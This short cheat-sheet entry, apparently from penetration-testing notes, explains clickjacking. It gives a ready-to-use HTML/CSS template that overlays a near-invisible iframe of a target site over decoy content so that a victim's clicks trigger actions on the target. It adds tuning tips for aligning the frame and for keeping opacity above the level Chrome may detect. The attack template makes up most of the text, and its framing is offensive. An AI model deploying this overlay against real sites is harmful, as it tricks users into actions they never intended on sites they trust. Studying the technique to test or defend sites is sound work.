# Clickjacking

Overlay the target site as a transparent iframe on a decoy page, so a click on the decoy
lands on the target action.

```html
<head>
	<style>
		#target_website {
			position:relative;
			width:128px;
			height:128px;
			opacity:0.00001;
			z-index:2;
			}
		#decoy_website {
			position:absolute;
			width:300px;
			height:400px;
			z-index:1;
			}
	</style>
</head>
...
<body>
	<div id="decoy_website">
	...decoy web content here...
	</div>
	<iframe id="target_website" src="https://vulnerable-website.com">
	</iframe>
</body>
```

- `width` / `height` / `position`: line the target action up with the decoy.
- `z-index`: stacking order; the iframe sits above the decoy.
- `opacity`: near 0 hides the iframe; Chrome may detect values that are too low.
